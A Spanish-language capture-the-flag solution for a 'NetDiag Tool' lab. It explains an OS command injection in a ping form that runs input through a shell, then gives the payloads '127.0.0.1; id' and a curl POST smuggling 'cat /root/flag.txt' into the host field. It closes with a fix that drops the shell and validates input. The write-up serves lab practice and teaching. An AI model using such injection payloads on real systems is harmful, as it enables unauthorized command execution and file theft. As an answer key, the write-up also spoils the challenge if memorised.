# Solución: Command Injection: NetDiag Tool

## Vulnerabilidad

Inyección de comandos del sistema operativo (CWE-78). El servidor construye la orden
`ping -c 2 <host>` concatenando lo que escribe el usuario y la ejecuta con una shell
(`subprocess.check_output(..., shell=True)`). Cualquier metacarácter de shell (`;`, `&&`, `|`,
`$( )`) permite ejecutar otras órdenes.

## Herramientas

Navegador o `curl`.

## Pasos

1. Prueba el uso normal con `127.0.0.1`: la página muestra la salida del ping.
2. Comprueba la inyección con una orden inofensiva: `127.0.0.1; id`. Si aparece la salida de `id`,
   la shell ejecuta lo que añades.
3. Lee la flag:

   ```bash
   curl -X POST http://<IP>/ --data-urlencode 'host=x; cat /root/flag.txt'
   ```

   (o escribe `x; cat /root/flag.txt` en el formulario). La flag aparece en la salida.

## La flag

Cambia en cada instancia: tiene la forma `CTF{..._<16 caracteres hexadecimales>}`.

## Cómo se corrige

No usar una shell: pasar los argumentos como lista (`subprocess.run(["ping", "-c", "2", host])`) y
validar que `host` sea una IP o un nombre de dominio válido.
